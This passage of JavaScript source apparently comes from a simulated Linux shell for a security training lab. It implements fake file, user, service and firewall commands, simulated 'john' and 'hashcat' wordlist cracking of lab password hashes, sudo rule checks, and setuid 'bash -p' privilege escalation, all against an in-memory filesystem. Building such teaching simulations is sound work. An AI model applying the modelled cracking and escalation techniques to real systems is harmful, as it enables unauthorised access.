      if (!x.fs.can(x.u, dirname(p), "w")) throw E(`rm: cannot remove '${a}': Permission denied`);
      if (["/", "/usr", "/bin", "/etc", "/usr/bin"].includes(p)) throw E("rm: refusing to remove a system directory");
      x.fs.rm(p);
      x.w.emit("fs", { host: x.h.name, path: p, rm: true });
    }
  });
  var copy = (x, move) => {
    const { _ } = opt(x.args);
    if (_.length < 2) throw E(`${x.name}: missing file operand`);
    const dst = _.pop(), D = x.path(dst);
    for (const a of _) {
      const s2 = x.path(a), n = x.fs.get(s2);
      if (!n) throw E(`${x.name}: cannot stat '${a}': No such file or directory`);
      const to = x.fs.get(D)?.type === "d" ? (D === "/" ? "" : D) + "/" + basename(s2) : D;
      if (!x.fs.can(x.u, s2, "r")) throw E(`${x.name}: cannot open '${a}' for reading: Permission denied`);
      if (n.type === "d" && !move && !/r|R|a/.test(x.args.join("").match(/-\w+/)?.[0] || "")) throw E(`cp: -r not specified; omitting directory '${a}'`);
      if (!x.fs.canCreate(x.u, to)) throw E(`${x.name}: cannot create regular file '${to}': Permission denied`);
      for (const p of x.fs.walk(s2)) {
        const m2 = x.fs.get(p), t2 = to + p.slice(s2.length);
        if (m2.type === "d") x.fs.mkdirp(t2, { owner: x.u.name });
        else x.fs.put(t2, m2.content, move ? { ...m2, mtime: m2.mtime } : { mode: m2.mode & 511, owner: x.u.name, group: x.u.name });
      }
      if (move) x.fs.rm(s2);
      x.w.emit("fs", { host: x.h.name, path: to });
    }
  };
  def("cp", (x) => copy(x, false));
  def("mv", (x) => copy(x, true));
  def("chmod", (x) => {
    const { _ } = { _: x.args.filter((a) => a !== "-R") };
    const [m2, ...F] = _;
    if (!F.length) throw E("chmod: missing operand");
    for (const a of F) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) throw E(`chmod: cannot access '${a}': No such file or directory`);
      if (x.u.uid !== 0 && n.owner !== x.u.name) throw E(`chmod: changing permissions of '${a}': Operation not permitted`);
      for (const q of x.args.includes("-R") ? x.fs.walk(p) : [p]) {
        const g = x.fs.get(q);
        if (/^[0-7]{3,4}$/.test(m2)) g.mode = parseInt(m2, 8);
        else for (const part of m2.split(",")) {
          const k = part.match(/^([ugoa]*)([+\-=])([rwxst]*)$/);
          if (!k) throw E(`chmod: invalid mode: '${m2}'`);
          const who = k[1] && !k[1].includes("a") ? k[1] : "ugo";
          let b = 0;
          for (const w of who) {
            const s2 = { u: 6, g: 3, o: 0 }[w];
            for (const r of k[3]) {
              if (r === "s") b |= w === "u" ? 2048 : w === "g" ? 1024 : 0;
              else if (r === "t") b |= 512;
              else b |= { r: 4, w: 2, x: 1 }[r] << s2;
            }
          }
          if (k[2] === "+") g.mode |= b;
          else if (k[2] === "-") g.mode &= ~b;
          else {
            for (const w of who) g.mode &= ~(7 << { u: 6, g: 3, o: 0 }[w]);
            g.mode |= b;
          }
        }
      }
      x.w.emit("fs", { host: x.h.name, path: p });
    }
  });
  def("chown", (x) => {
    x.root();
    const [o, ...F] = x.args.filter((a) => a !== "-R");
    const [u, g] = o.split(":");
    for (const a of F) for (const q of x.fs.walk(x.path(a))) {
      const n = x.fs.get(q);
      if (u) n.owner = u;
      if (g) n.group = g;
      x.w.emit("fs", { host: x.h.name, path: q });
    }
  });
  def("stat", (x) => {
    for (const a of x.args) {
      const p = x.path(a), n = x.fs.get(p);
      if (!n) throw E(`stat: cannot statx '${a}': No such file or directory`);
      x.out(`  File: ${a}
  Size: ${(n.content || "").length}
Access: (${n.mode.toString(8).padStart(4, "0")}/${modeStr(n)})  Uid: (${n.owner})  Gid: (${n.group})
Modify: ${new Date(n.mtime).toISOString()}
`);
    }
  });
  def("file", (x) => {
    for (const a of x.args) {
      const n = x.fs.get(x.path(a));
      if (!n) {
        x.out(`${a}: cannot open (No such file or directory)
`);
        continue;
      }
      const s2 = n.content || "";
      x.out(`${a}: ${n.type === "d" ? "directory" : s2.startsWith("\x7FELF") ? "ELF 64-bit LSB pie executable, x86-64, dynamically linked, stripped" : s2.startsWith("MZ") ? "PE32+ executable (GUI) x86-64, for MS Windows" : s2.startsWith("#!") ? `${s2.split("\n")[0].slice(2).trim()} script, ASCII text executable` : /PRIVATE KEY/.test(s2) ? "OpenSSH private key" : s2.startsWith("PK") ? "Zip archive data" : s2 ? "ASCII text" : "empty"}
`);
    }
  });
  def("strings", (x) => {
    const s2 = x.input(opt(x.args, "n")._);
    x.out((s2.match(/[\x20-\x7e]{4,}/g) || []).join("\n") + "\n");
  });
  def("xxd hexdump", (x) => {
    const { f, _ } = opt(x.args, "l");
    if (f.r) return x.out((x.input(_).replace(/\s/g, "").match(/../g) || []).map((h2) => String.fromCharCode(parseInt(h2, 16))).join(""));
    const s2 = x.input(_).slice(0, +(f.l || 512));
    if (f.p) return x.out([...s2].map((ch) => ch.charCodeAt(0).toString(16).padStart(2, "0")).join("") + "\n");
    for (let i = 0; i < s2.length; i += 16) {
      const k = s2.slice(i, i + 16);
      x.out(`${i.toString(16).padStart(8, "0")}: ${pad([...k].map((ch) => (ch.charCodeAt(0) & 255).toString(16).padStart(2, "0")).join("").replace(/(.{4})/g, "$1 "), 40)} ${k.replace(/[^\x20-\x7e]/g, ".")}
`);
    }
  });
  def("diff", (x) => {
    const [a, b] = x.args.filter((q) => q[0] !== "-").map((p) => lines(x.read(p)));
    const A = new Set(a), B = new Set(b);
    let d = 0;
    a.forEach((l, i) => {
      if (!B.has(l)) {
        d = 1;
        x.out(c.red(`${i + 1}< ${l}
`));
      }
    });
    b.forEach((l, i) => {
      if (!A.has(l)) {
        d = 1;
        x.out(c.green(`${i + 1}> ${l}
`));
      }
    });
    return d;
  });
  def("nano vim vi edit", async (x) => {
    const a = x.args.find((q) => q[0] !== "-");
    if (!a) throw E(`${x.name}: give a file name, for example: ${x.name} notes.txt`);
    const p = x.path(a), n = x.fs.get(p);
    if (n?.type === "d") throw E(`${a} is a directory`);
    if (n && !x.fs.can(x.u, p, "r")) throw E(`${x.name}: ${a}: Permission denied`);
    if (!x.io.edit) throw E(`${x.name}: needs an interactive terminal`);
    x.io.edit({ host: x.h, path: p, user: x.u, fs: x.fs });
    x.out(c.dim(`Opened ${p} in the editor window.${x.fs.canCreate(x.u, p) ? "" : " Read-only for you: use sudo to change it."}
`));
  });
  def("base64", (x) => {
    const { f, _ } = opt(x.args, "w");
    const s2 = x.input(_);
    try {
      x.out(f.d || f.decode ? b64d(s2) : b64e(s2) + "\n");
    } catch {
      throw E("base64: invalid input");
    }
  });
  var HF = { md5sum: md52, sha1sum: sha12, sha256sum: sha2562, sha512sum: sha5122 };
  for (const k in HF) def(k, (x) => {
    const { f, _ } = opt(x.args);
    if (f.c) {
      let bad = 0;
      for (const l of lines(x.input(_))) {
        const [h2, p] = l.split(/\s+\*?/);
        let ok = false;
        try {
          ok = HF[k](x.read(p)) === h2;
        } catch {
        }
        if (!ok) bad++;
        x.out(`${p}: ${ok ? c.green("OK") : c.red("FAILED")}
`);
      }
      if (bad) x.err(`${k}: WARNING: ${bad} computed checksum(s) did NOT match
`);
      return bad ? 1 : 0;
    }
    if (!_.length) return x.out(`${HF[k](x.stdin ?? "")}  -
`);
    for (const p of _) x.out(`${HF[k](x.read(p))}  ${p}
`);
  });
  def("hashid", (x) => {
    const h2 = (x.args[0] || x.stdin || "").trim();
    const t2 = h2.startsWith("$sim$") ? ["Lab shadow hash (salted SHA-256, john format: simshadow)"] : /^\$2[aby]\$/.test(h2) ? ["bcrypt"] : /^[a-f0-9]{32}$/i.test(h2) ? ["MD5", "NTLM", "MD4"] : /^[a-f0-9]{40}$/i.test(h2) ? ["SHA-1"] : /^[a-f0-9]{64}$/i.test(h2) ? ["SHA-256"] : /^[a-f0-9]{128}$/i.test(h2) ? ["SHA-512"] : null;
    x.out(t2 ? `Analyzing '${h2}'
${t2.map((q) => `[+] ${q}`).join("\n")}
` : "Unknown hash format\n");
  });
  def("openssl", async (x) => {
    const [sub, ...r] = x.args;
    const V = "in out pass iter";
    const f = {};
    const _ = [];
    for (let i = 0; i < r.length; i++) {
      const k = r[i].replace(/^-/, "");
      if (r[i][0] === "-" && V.split(" ").includes(k)) f[k] = r[++i];
      else if (r[i][0] === "-") f[k] = true;
      else _.push(r[i]);
    }
    if (sub === "rand") {
      const b = crypto.getRandomValues(new Uint8Array(+_[0] || 16));
      return x.out((f.base64 ? btoa(String.fromCharCode(...b)) : [...b].map((q) => q.toString(16).padStart(2, "0")).join("")) + "\n");
    }
    if (sub === "dgst") return x.out(`SHA2-256(${_[0] || "stdin"})= ${sha2562(x.input(_))}
`);
    if (sub === "enc") {
      if (!f["aes-256-cbc"]) throw E("openssl: this lab supports the -aes-256-cbc cipher");
      const pw = String(f.pass || "").replace(/^pass:/, "") || await x.prompt("enter AES-256-CBC password:", true);
      if (!pw) throw E("openssl: no password given");
      const src = f.in ? x.read(f.in) : x.stdin ?? "", iter = +(f.iter || 1e4);
      const kd = async (salt) => {
        const k = await crypto.subtle.importKey("raw", enc(pw), "PBKDF2", false, ["deriveBits"]);
        const b = new Uint8Array(await crypto.subtle.deriveBits({ name: "PBKDF2", salt, iterations: iter, hash: "SHA-256" }, k, 384));
        return [await crypto.subtle.importKey("raw", b.slice(0, 32), "AES-CBC", false, ["encrypt", "decrypt"]), b.slice(32)];
      };
      let o;
      if (f.d) {
        try {
          const raw = Uint8Array.from(atob(src.replace(/\s/g, "")), (q) => q.charCodeAt(0));
          const [k, iv] = await kd(raw.slice(8, 16));
          o = new TextDecoder().decode(await crypto.subtle.decrypt({ name: "AES-CBC", iv }, k, raw.slice(16)));
        } catch {
          throw E("bad decrypt (wrong password, or the file is not base64: add -a)");
        }
      } else {
        const salt = crypto.getRandomValues(new Uint8Array(8)), [k, iv] = await kd(salt), ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-CBC", iv }, k, enc(src)));
        o = btoa(String.fromCharCode(...enc("Salted__"), ...salt, ...ct)).replace(/(.{64})/g, "$1\n").trim() + "\n";
        if (!f.a) x.err(c.dim("note: output is base64 (-a) in this lab\n"));
      }
      if (f.out) x.write(f.out, o);
      else x.out(o);
      return 0;
    }
    throw E("usage: openssl enc|dgst|rand ...");
  });
  var wl = (x, p) => lines(x.read(p)).filter(Boolean);
  async function crack(x, hashes, words, fn) {
    const found = [];
    let n = 0;
    for (const w of words) {
      if (++n % 200 === 0) await x.sleep(120);
      for (const h2 of hashes) if (!h2.pw && fn(w, h2)) {
        h2.pw = w;
        found.push(h2);
        x.out(`${c.yellow(pad(w, 20))} (${h2.user || "?"})
`);
      }
      if (hashes.every((h2) => h2.pw)) break;
    }
    return { found, n };
  }
  def("john", async (x) => {
    const { f, _ } = opt(x.args);
    if (!_.length) throw E("usage: john --wordlist=FILE [--format=raw-md5|raw-sha256|simshadow] HASHFILE");
    const pot = x.h.pot ??= {};
    const H = lines(x.read(_[0])).filter(Boolean).map((l) => {
      const p = l.split(":");
      const h2 = p.length > 1 ? p[1].replace(/^!/, "") : p[0];
      return { user: p.length > 1 ? p[0] : "", h: h2.trim() };
    }).filter((h2) => h2.h && h2.h !== "*" && h2.h.length > 20);
    if (f.show) {
      const K2 = H.filter((h2) => pot[h2.h]);
      K2.forEach((h2) => x.out(`${h2.user || "?"}:${pot[h2.h]}
`));
      return x.out(`
${K2.length} password hash${K2.length === 1 ? "" : "es"} cracked, ${H.length - K2.length} left
`);
    }
    if (!H.length) throw E("No password hashes loaded (see FAQ)");
    const h0 = H[0].h, kind = f.format || (h0.startsWith("$sim$") ? "simshadow" : { 32: "raw-md5", 40: "raw-sha1", 64: "raw-sha256" }[h0.length]);
    const fn = { "raw-md5": (w, h2) => md52(w) === h2.h, "raw-sha1": (w, h2) => sha12(w) === h2.h, "raw-sha256": (w, h2) => sha2562(w) === h2.h, simshadow: (w, h2) => {
      const [, , s2, d] = h2.h.split("$");
      return sha2562(s2 + w) === d;
    } }[kind.toLowerCase()];
    if (!fn) throw E(`Unknown ciphertext format name requested: ${kind}`);
    x.out(`Loaded ${H.length} password hash${H.length > 1 ? "es" : ""} (${kind})
`);
    await x.sleep(500);
    const t2 = f.wordlist;
    if (!t2 || t2 === true) x.out(c.dim("No --wordlist given, using /usr/share/wordlists/common.txt\n"));
    const { found, n } = await crack(x, H, wl(x, t2 && t2 !== true ? t2 : "/usr/share/wordlists/common.txt"), fn);
    found.forEach((h2) => pot[h2.h] = h2.pw);
    x.out(`${found.length}g ${n} words tried. Session completed.
`);
    x.w.emit("cracked", { users: found.map((h2) => h2.user), pws: found.map((h2) => h2.pw) });
  });
  def("hashcat", async (x) => {
    const { f, _ } = opt(x.args, "m a o");
    const fn = { 0: md52, 100: sha12, 1400: sha2562 }[f.m ?? 0];
    if (!fn) throw E("hashcat: this lab supports -m 0 (MD5), 100 (SHA1) and 1400 (SHA2-256)");
    if (_.length < 2) throw E("usage: hashcat -m MODE -a 0 HASHFILE WORDLIST");
    const H = lines(x.read(_[0])).filter(Boolean).map((l) => {
      const p = l.split(":");
      return { user: p[1] ? p[0] : "", h: p[1] || p[0] };
    });
    x.out("hashcat (v6.2.6) starting\n");
    const { found, n } = await crack(x, H, wl(x, _[1]), (w, h2) => fn(w) === h2.h);
    x.out(`
Status...........: ${found.length === H.length ? "Cracked" : "Exhausted"}
Recovered........: ${found.length}/${H.length}
Progress.........: ${n}
`);
    x.w.emit("cracked", { users: found.map((h2) => h2.user), pws: found.map((h2) => h2.pw) });
  });
  def("whoami", (x) => x.out(x.u.name + "\n"));
  def("id", (x) => {
    const u = x.args[0] ? x.h.users[x.args[0]] : x.u;
    if (!u) throw E(`id: '${x.args[0]}': no such user`);
    x.out(`uid=${u.uid}(${u.name}) gid=${u.uid}(${u.name}) groups=${u.groups.map((g) => `${g === u.name ? u.uid : g === "sudo" ? 27 : g === "adm" ? 4 : 990}(${g})`).join(",")}
`);
  });
  def("groups", (x) => x.out(x.u.groups.join(" ") + "\n"));
  def("hostname", (x) => x.out(x.args.includes("-I") ? x.h.ips.join(" ") + "\n" : x.h.name + "\n"));
  def("uname", (x) => x.out(x.args[0] === "-a" ? `Linux ${x.h.name} 6.1.0-28-amd64 #1 SMP x86_64 GNU/Linux
` : "Linux\n"));
  def("date", (x) => x.out((/* @__PURE__ */ new Date()).toString() + "\n"));
  def("uptime", (x) => x.out(` ${hms(Date.now())} up 9 days,  2:14,  ${x.h.sessions.length + 1} users,  load average: ${(x.h.procs.reduce((a, p) => a + p.cpu, 0) / 100 + 0.08).toFixed(2)}, 0.10, 0.09
`));
  def("w who", (x) => {
    x.out("USER     TTY      FROM             LOGIN@\n");
    x.h.sessions.filter((s2) => x.h.procs.some((p) => p.pid === s2.pid)).forEach((s2, i) => x.out(`${pad(s2.user, 8)} pts/${i}    ${pad(s2.src, 16)} ${hms(s2.t).slice(0, 5)}
`));
  });
  def("last", (x) => {
    [...x.h.sessions].reverse().forEach((s2, i) => x.out(`${pad(s2.user, 8)} pts/${i}    ${pad(s2.src, 16)} ${lsDate(s2.t)}${x.h.procs.some((p) => p.pid === s2.pid) ? "   still logged in" : ""}
`));
  });
  function sudoRules(h2, u) {
    const R = [];
    for (const l of lines(h2.fs.read("/etc/sudoers"))) {
      const m2 = l.match(/^(%?[\w-]+)\s+ALL=\(([^)]+)\)\s*(NOPASSWD:)?\s*(.+)$/);
      if (m2 && (m2[1] === u.name || m2[1][0] === "%" && u.groups.includes(m2[1].slice(1)))) R.push({ as: m2[2], np: !!m2[3], cmds: m2[4].split(",").map((s2) => s2.trim()) });
    }
    return R;
  }
  async function askPw(x, u, t2) {
    for (let i = 0; i < 3; i++) {
      const p = await x.prompt(t2, true);
      if (p == null) return false;
      if (u.pass && p === u.pass) return true;
      await x.sleep(400);
      x.err("Sorry, try again.\n");
    }
    return false;
  }
  def("sudo", async (x) => {
    let a = [...x.args], as = "root";
    const R = sudoRules(x.h, x.u);
    const list = a[0] === "-l";
    while (a[0]?.[0] === "-" && !list) {
      const k = a.shift();
      if (k === "-u") as = a.shift();
      else if (k === "-i" || k === "-s") a = ["bash"];
    }
    if (!list && !a.length) throw E("usage: sudo command");
    const root = x.u.uid === 0;
    const tgt = x.h.users[as];
    if (!tgt) throw E(`sudo: unknown user ${as}`);
    const full = (n) => n.includes("/") ? x.path(n) : n === "bash" || n === "sh" ? "/bin/" + n : "/usr/bin/" + n;
    let ok = root ? { np: true } : null;
    if (list) {
      if (!R.length) throw E(`Sorry, user ${x.u.name} may not run sudo on ${x.h.name}.`);
      if (!root && !R.some((r) => r.np) && !await askPw(x, x.u, `[sudo] password for ${x.u.name}: `)) return 1;
      x.out(`User ${x.u.name} may run the following commands on ${x.h.name}:
`);
      R.forEach((r) => x.out(`    (${r.as}) ${r.np ? "NOPASSWD: " : ""}${r.cmds.join(", ")}
`));
      return 0;
    }
    const want = full(a[0]);
    if (!ok) {
      for (const r of R) if (r.cmds.some((q) => q === "ALL" || q.split(" ")[0] === want && (!q.includes(" ") || q === [want, ...a.slice(1)].join(" ")))) {
        if (!ok || r.np) ok = r;
      }
    }
    if (!ok) {
      x.w.log(x.h, "auth", `sudo: ${x.u.name} : command not allowed ; USER=root ; COMMAND=${want}`, { user: x.u.name, type: "sudo_fail", sev: "med" });
      throw E(R.length ? `Sorry, user ${x.u.name} is not allowed to execute '${want} ${a.slice(1).join(" ")}' as root on ${x.h.name}.` : `${x.u.name} is not in the sudoers file.`);
    }
    if (!ok.np && !x.sh.f.sudoOk) {
      if (!await askPw(x, x.u, `[sudo] password for ${x.u.name}: `)) return 1;
      x.sh.f.sudoOk = true;
    }
    if (x.h.name !== "tayri") x.w.log(x.h, "auth", `sudo: ${x.u.name} : TTY=pts/0 ; PWD=${x.sh.f.cwd} ; USER=${as} ; COMMAND=${want} ${a.slice(1).join(" ")}`.trim(), { user: x.u.name, type: "sudo", sev: "info" });
    return x.call(a, tgt);
  });
  def("su", async (x) => {
    const n = x.args.filter((a) => a !== "-")[0] || "root", u = x.h.users[n];
    if (!u) throw E(`su: user ${n} does not exist`);
    if (x.u.uid !== 0 && !await (async () => {
      const p = await x.prompt("Password: ", true);
      return p != null && u.pass === p && !u.locked;
    })()) {
      x.w.log(x.h, "auth", `su: FAILED SU (to ${n}) ${x.u.name} on pts/0`, { user: x.u.name, type: "su_fail", sev: "med" });
      throw E("su: Authentication failure");
    }
    x.w.log(x.h, "auth", `su: (to ${n}) ${x.u.name} on pts/0`, { user: x.u.name, type: "su" });
    x.sh.push(x.h, n, { pid: x.sh.f.pid });
    x.w.emit("priv", { host: x.h.name, user: n });
  });
  def("bash sh dash", async (x) => {
    const p = x.args.includes("-p"), a = x.args.filter((q) => q !== "-p" && q !== "-i");
    let u = x.u;
    if (x.u.suid) u = p ? x.u.suid : x.h.users[x.u.name];
    if (a[0] === "-c") {
      const f = { ...x.sh.f, u };
      x.sh.frames.push(f);
      const d = x.sh.frames.length;
      const rc = await x.sh.exec(a[1] || "", { ...x.io, out: x.out, nested: true });
      if (x.sh.frames.length === d) x.sh.frames.pop();
      return rc;
    }
    if (a[0]) return x.sh.script(x.read(a[0]), a.slice(1), x, u);
    if (x.stdin) return x.sh.script(x.stdin, [], x, u);
    if (x.sh.quiet) return 0;
    x.sh.push(x.h, u.name, { cwd: x.sh.f.cwd, pid: x.sh.f.pid });
    if (u.uid === 0 && x.sh.frames.slice(0, -1).every((f) => f.h !== x.h || f.u.uid !== 0) && x.h.name !== "tayri") {
      x.w.log(x.h, "proc", `audit: uid change ${x.sh.frames.at(-2).u.uid} -> 0 exe=/bin/${x.name}`, { type: "privesc", sev: "high", user: x.sh.frames.at(-2).u.name });
      x.w.emit("priv", { host: x.h.name, user: "root" });
    }
  });
  def("passwd", async (x) => {
    const n = x.args.find((a2) => a2[0] !== "-") || x.u.name, u = x.h.users[n];
    if (!u) throw E(`passwd: user '${n}' does not exist`);
    if (n !== x.u.name && x.u.uid !== 0) throw E("passwd: You may not view or modify password information for " + n);
    if (x.args.includes("-l")) {
      x.root();
      u.locked = true;
      x.h.syncUsers();
      x.out("passwd: password expiry information changed.\n");
      x.w.emit("user", { host: x.h.name, user: n });
      return;
    }
    const a = await x.prompt("New password: ", true);
    if (a == null) return 1;
    if (a.length < 8) throw E("BAD PASSWORD: The password is shorter than 8 characters");
    if (x.h.w.data.words?.has(a)) throw E("BAD PASSWORD: it is in a common password list");
    if (await x.prompt("Retype new password: ", true) !== a) throw E("Sorry, passwords do not match.");
    u.pass = a;
    x.h.syncUsers();
    x.out("passwd: password updated successfully\n");
    x.w.log(x.h, "auth", `passwd: password changed for ${n}`, { user: n, type: "passwd" });
    x.w.emit("user", { host: x.h.name, user: n, pass: true });
  });
  def("usermod", (x) => {
    x.root();
    const n = x.args[x.args.length - 1], u = x.h.users[n];
    if (!u) throw E(`usermod: user '${n}' does not exist`);
    if (x.args.includes("-L")) u.locked = true;
    if (x.args.includes("-U")) u.locked = false;
    const s2 = x.args.indexOf("-s");
    if (s2 >= 0) {
      u.shell = x.args[s2 + 1];
      u.nologin = /nologin|false/.test(u.shell);
    }
    x.h.syncUsers();
    x.w.log(x.h, "auth", `usermod: change user '${n}'`, { user: n, type: "usermod" });
    x.w.emit("user", { host: x.h.name, user: n });
  });
  def("userdel deluser", (x) => {
    x.root();
    const n = x.args.find((a) => a[0] !== "-");
    if (!x.h.users[n]) throw E(`userdel: user '${n}' does not exist`);
    if (n === "root") throw E("userdel: refusing to delete root");
    if (x.args.includes("-r")) x.fs.rm(x.h.users[n].home);
    delete x.h.users[n];
    x.h.procs.filter((p) => p.user === n).forEach((p) => x.h.kill(p.pid));
    x.h.syncUsers();
    x.w.log(x.h, "auth", `userdel: delete user '${n}'`, { user: n, type: "userdel" });
    x.w.emit("user", { host: x.h.name, user: n, gone: true });
  });
  def("useradd adduser", (x) => {
    x.root();
    const n = x.args[x.args.length - 1];
    if (x.h.users[n]) throw E(`useradd: user '${n}' already exists`);
    x.h.addUser(n);
    x.w.log(x.h, "auth", `useradd: new user: name=${n}`, { user: n, type: "useradd", sev: "med" });
  });
  def("ps", (x) => {
    const full = x.args.join("").match(/a|e/);
    x.out(full ? "USER         PID %CPU %MEM COMMAND\n" : "  PID CMD\n");
    x.h.procs.filter((p) => full || p.user === x.u.name).sort((a, b) => a.pid - b.pid).forEach((p) => x.out(full ? `${pad(p.user, 10)} ${lpad(p.pid, 5)} ${lpad((+p.cpu).toFixed(1), 4)} ${lpad((+p.mem).toFixed(1), 4)} ${p.cmd}
` : `${lpad(p.pid, 5)} ${p.cmd}
`));
  });
  def("top", (x) => {
    x.out(`top - ${hms(Date.now())}  Tasks: ${x.h.procs.length} total

  PID USER      %CPU %MEM COMMAND
`);
    [...x.h.procs].sort((a, b) => b.cpu - a.cpu).slice(0, 12).forEach((p) => x.out(`${lpad(p.pid, 5)} ${pad(p.user, 9)} ${lpad((+p.cpu).toFixed(1), 4)} ${lpad((+p.mem).toFixed(1), 4)} ${p.cmd}
`));
  });
  var kill1 = (x, p) => {
    if (x.u.uid !== 0 && p.user !== x.u.name) throw E(`${x.name}: (${p.pid}) - Operation not permitted`);
    if (p.pid === 1) throw E("kill: refusing to stop init");
    x.h.kill(p.pid);
    x.h.sessions = x.h.sessions.filter((s2) => s2.pid !== p.pid);
  };
  def("kill", (x) => {
    const ids = x.args.filter((a) => /^\d+$/.test(a));
    if (!ids.length) throw E("usage: kill [-9] PID");
    for (const i of ids) {
      const p = x.h.procs.find((q) => q.pid === +i);
      if (!p) throw E(`kill: (${i}) - No such process`);
      kill1(x, p);
    }
  });
  def("pkill killall", (x) => {
    const { f, _ } = opt(x.args, "u");
    const M = x.h.procs.filter((p) => (f.u ? p.user === f.u : true) && (_.length ? (f.f || x.name === "killall" ? p.cmd : p.cmd.split(" ")[0]).includes(_[0]) : !!f.u) && p.pid !== 1);
    if (!M.length) return 1;
    M.forEach((p) => kill1(x, p));
  });
  def("ss netstat", (x) => {
    const all = x.args.join(""), L = /l/.test(all), prog = /p/.test(all);
    x.out(`${pad("State", 10)} ${pad("Local Address:Port", 24)} ${pad("Peer Address:Port", 24)}${prog ? "Process" : ""}
`);
    if (L || /a/.test(all)) {
      for (const s2 of Object.values(x.h.svc)) if (s2.active && s2.port) x.out(`${pad("LISTEN", 10)} ${pad(`${s2.bind}:${s2.port}`, 24)} ${pad("0.0.0.0:*", 24)}${prog ? `users:(("${s2.product.toLowerCase()}",pid=${s2.pid}))` : ""}
`);
    }
    if (!L) for (const k of x.h.conns) x.out(`${pad("ESTAB", 10)} ${pad(k.local, 24)} ${pad(k.peer, 24)}${prog ? `users:(("${k.prog}",pid=${k.pid}))` : ""}
`);
    for (const [k] of x.w.listeners) if (L && x.h.ips.includes(k.split(":")[0])) x.out(`${pad("LISTEN", 10)} ${pad("0.0.0.0:" + k.split(":")[1], 24)} ${pad("0.0.0.0:*", 24)}${prog ? 'users:(("nc"))' : ""}
`);
  });
  var svcName = (h2, n = "") => {
    n = n.replace(/\.service$/, "");
    return n === "sshd" ? "ssh" : n;
  };
  def("systemctl", (x) => {
    const [act, ...r] = x.args.filter((a) => !a.startsWith("--")), n = svcName(x.h, r[0]);
    if (!act || act === "list-units") {
      for (const [k, s3] of Object.entries(x.h.svc)) x.out(`${s3.active ? c.green("\u25CF") : c.dim("\u25CB")} ${pad(k + ".service", 26)} ${pad(s3.active ? "active" : "inactive", 9)} ${s3.product} ${s3.version}
`);
      return;
    }
    if (act === "daemon-reload") return;
    const s2 = x.h.svc[n];
    if (!s2) throw E(`Unit ${n}.service could not be found.`, 5);
    if (act === "status" || act === "is-active") {
      if (act === "is-active") return x.out(s2.active ? "active\n" : "inactive\n");
      x.out(`${s2.active ? c.green("\u25CF") : c.dim("\u25CB")} ${n}.service - ${s2.product}
     Loaded: loaded (/lib/systemd/system/${n}.service; ${s2.enabled ? "enabled" : "disabled"})
     Active: ${s2.active ? c.green("active (running)") : c.red("inactive (dead)")}
${s2.active ? `   Main PID: ${s2.pid}
` : ""}`);
      return s2.active ? 0 : 3;
    }
    x.root();
    if (["start", "restart", "reload"].includes(act)) {
      if (n === "ssh" && !/^\s*Port \d+/mi.test(x.fs.read("/etc/ssh/sshd_config"))) x.err(c.dim("note: no Port line in sshd_config, using 22\n"));
      x.h.startSvc(n);
    } else if (act === "stop") x.h.stopSvc(n);
    else if (act === "enable" || act === "disable") {
      s2.enabled = act === "enable";
      if (x.args.includes("--now")) s2.enabled ? x.h.startSvc(n) : x.h.stopSvc(n);
      x.out(`${s2.enabled ? "Created" : "Removed"} symlink /etc/systemd/system/multi-user.target.wants/${n}.service
`);
    } else throw E(`Unknown command verb ${act}.`);
    x.w.log(x.h, "sys", `systemd[1]: ${act} ${n}.service`, { type: "svc" });
  });
  def("service", (x) => x.call(["systemctl", x.args[1] || "status", x.args[0]]));
  def("journalctl", (x) => {
    const { f, _ } = opt(x.args, "u n");
    const S = f.u ? { ssh: "auth", sshd: "auth", nginx: "web", fail2ban: "sys" }[f.u] || "sys" : null;
    if (x.u.uid !== 0 && !x.u.groups.includes("adm")) throw E("Hint: You are currently not seeing messages from other users and the system. Use sudo.");
    void _;
    const L = x.w.events.filter((e) => e.host === x.h.name && (!S || e.source === S)).slice(-(+f.n || 200));
    x.out(L.map((e) => e.source === "web" ? e.msg : `${syslogDate(e.t)} ${e.host} ${e.msg}`).join("\n") + "\n");
  });
  def("crontab", (x) => {
    const { f } = opt(x.args, "u");
    const n = f.u || x.u.name;
    if (f.u && x.u.uid !== 0) throw E("must be privileged to use -u");
    const p = "/var/spool/cron/" + n;
    if (f.r) {
      x.fs.rm(p);
      x.w.emit("fs", { host: x.h.name, path: p, rm: true });
      return;
    }
    if (f.e) {
      x.io.edit?.({ host: x.h, path: p, user: x.h.users.root, fs: x.fs });
      return;
    }
    if (!x.fs.get(p)) throw E(`no crontab for ${n}`);
    x.out(x.fs.read(p));
  });
  def("df", (x) => x.out("Filesystem     Size  Used Avail Use% Mounted on\n/dev/vda1       40G   11G   27G  29% /\n"));
  def("free", (x) => x.out("               total        used        free\nMem:            3915        1204        2711\n"));
  def("ufw", (x) => {
    x.root();
    const F = x.h.fw, a = [...x.args].filter((q) => q !== "--force"), done = (m2) => {
      x.out(m2 + "\n");
      x.w.emit("fw", { host: x.h.name });
    };
    const NAMES = { ssh: 22, http: 80, https: 443, openssh: 22, "80,443": 80 };
    const rule = (act, r) => {
      r = r.filter((q) => q !== "in" && q !== "comment" && q !== "proto" && q !== "tcp");
      let from = "any", port = "any";
      for (let i = 0; i < r.length; i++) {
        if (r[i] === "from") {
          from = r[++i];
          if (from !== "any" && !isIp((from || "").split("/")[0])) throw E("ERROR: Bad source address");
        } else if (r[i] === "to") {
          if (r[i + 1] === "any") i++;
        } else if (r[i] === "port") port = r[++i];
        else {
          const t2 = r[i].toLowerCase().replace("/tcp", "");
          port = NAMES[t2] || t2;
        }
      }
      if (port !== "any" && !/^\d+$/.test(port)) throw E(`ERROR: Could not find a profile matching '${port}'`);
      return { act: act === "limit" ? "allow" : act, port: String(port), from, limit: act === "limit" };
    };
    const show = (r) => `${pad(r.port === "any" ? "Anywhere" : r.port, 26)} ${pad(r.limit ? "LIMIT IN" : r.act.toUpperCase() + " IN", 12)} ${r.from === "any" ? "Anywhere" : r.from}`;
    switch (a[0]) {
      case "enable":
        if (x.sh.f.via === "ssh" && !F.rules.some((r) => r.act === "allow" && (r.port === "22" || r.port === "any")) && F.def === "deny") x.err(c.yellow("Warning: no rule allows SSH. New SSH connections will be refused.\n"));
        if (!F.touched) F.def = "deny";
        F.on = true;
        return done("Firewall is active and enabled on system startup");
      case "disable":
        F.on = false;
        return done("Firewall stopped and disabled on system startup");
      case "reload":
        return done("Firewall reloaded");
      case "reset":
        F.rules = [];
        F.on = false;
        return done("Resetting all rules to installed defaults.");
      case "default":
